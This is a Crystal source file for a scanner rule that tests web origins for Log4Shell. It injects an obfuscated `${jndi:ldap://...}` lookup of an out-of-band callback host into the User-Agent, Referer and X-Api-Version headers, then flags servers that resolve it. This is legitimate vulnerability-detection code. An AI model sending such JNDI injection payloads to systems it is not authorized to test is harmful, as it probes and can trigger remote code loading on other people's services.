require "uri"
require "./types"
require "../out_of_band"
require "../../proxy/codec/http1"

module Gori
  module Probe
    module Active
      # Log4Shell-class JNDI lookup (CVE-2021-44228 and its kin), OUT-OF-BAND. A Java service that
      # logs a request header through a lookup-evaluating logger resolves `${jndi:ldap://host/x}`,
      # which makes it contact `host`. Nothing on the sending socket shows that, so like `ssrf_oast`
      # this plants an OAST payload and leaves the proof to `Probe::OutOfBand.sweep`.
      #
      # One request per origin, the captured request with the lookup in User-Agent, Referer and
      # X-Api-Version (one token for all three: a callback attributes to the request, not the
      # header). Inert without an OAST listener, like every OAST rule.
      #
      # The negative control is built into the payload. What else could make the target resolve the
      # OAST host: a log pipeline, analytics job or link scanner that extracts hostnames from
      # headers. So the literal token host is never on the wire: its first character is written as
      # the lookup `${::-c}`, which only a `${}`-evaluating engine turns back into `c`. Anything that
      # merely reads the bytes sees a host missing its first character, which no longer carries
      # the token, and its lookup never promotes.
      #
      # Providers that mint an HTTP URL (webhook.site, postbin, custom-http) carry the token in the
      # path, which a JNDI LDAP lookup never requests, so the rule is effectively inert with them;
      # interactsh and BOAST put the token in DNS and are the providers this check is for.
      class Log4ShellOast < Rule
        HEADERS = ["User-Agent", "Referer", "X-Api-Version"]
        DROP    = HEADERS.map(&.downcase).to_set
        HOST    = /\A[A-Za-z0-9][A-Za-z0-9.\-]*\z/

        def info : RuleInfo
          RuleInfo.new("log4shell_oast", "Log4Shell JNDI lookup (out-of-band)",
            "Once per origin, puts an obfuscated JNDI lookup of an OAST host in User-Agent, Referer and " \
            "X-Api-Version; flags the finding when the server resolves it.",
            Category::ACTIVE)
        end

        def dedup_key(detail : Store::FlowDetail, opts : Options = Options::DEFAULT) : String?
          return nil unless opts.oob
          eligible?(detail, opts) ? key_string(detail) : nil
        end

        def plan(detail : Store::FlowDetail, opts : Options = Options::DEFAULT) : Plan?
          minter = opts.oob || return nil
          return nil unless eligible?(detail, opts)
          payload, token, session_id = minter.mint || return nil
          host = lookup_host(payload) || return nil
          lookup = "${jndi:ldap://${::-#{host[0]}}#{host[1..]}/gori}"
          request = rebuild_with_headers(detail.request_head, detail.request_body, DROP,
            HEADERS.map { |h| "#{h}: #{lookup}" })
          candidate = OutOfBand::Candidate.new(
            token: token, payload: payload, session_id: session_id,
            code: "log4shell_oast", title: "Log4Shell JNDI lookup (out-of-band)",
            severity: Store::Severity::High,
            evidence: "JNDI lookup in User-Agent / Referer / X-Api-Version resolved an OAST host")
          Plan.new(request, [Param.new("headers", "User-Agent,Referer,X-Api-Version", token)],
            key_string(detail), oob: [candidate])
        end

        # Blind by construction: promotion happens in `OutOfBand.sweep` when the callback arrives.
        def detections(plan : Plan, result : Repeater::Result, detail : Store::FlowDetail) : Array(Detection)
          [] of Detection
        end

        private def eligible?(detail : Store::FlowDetail, opts : Options) : Bool
          head = detail.request_head
          return false if Proxy::Codec::Http1.obfuscated_header?(head)
          method, _, malformed = Proxy::Codec::Http1.parse_request_line(head)
          # One flow asks for the whole origin, so not the file a page loads first: the web server or
          # the CDN that hands it out logs with no Java.
          !malformed && method_allowed?(method.upcase, opts) && !static_file?(detail)
        end

        private def key_string(detail : Store::FlowDetail) : String
          row = detail.row
          "#{info.id}|#{row.scheme}://#{row.host}:#{row.port}"
        end

        # The DNS name to look up: a bare-host payload as minted, a URL payload's host.
        private def lookup_host(payload : String) : String?
          host = payload.includes?("://") ? URI.parse(payload).host : payload.partition('/')[0]
          host && host.size > 1 && HOST.matches?(host) ? host : nil
        rescue URI::Error
          nil
        end
      end
    end
  end
end
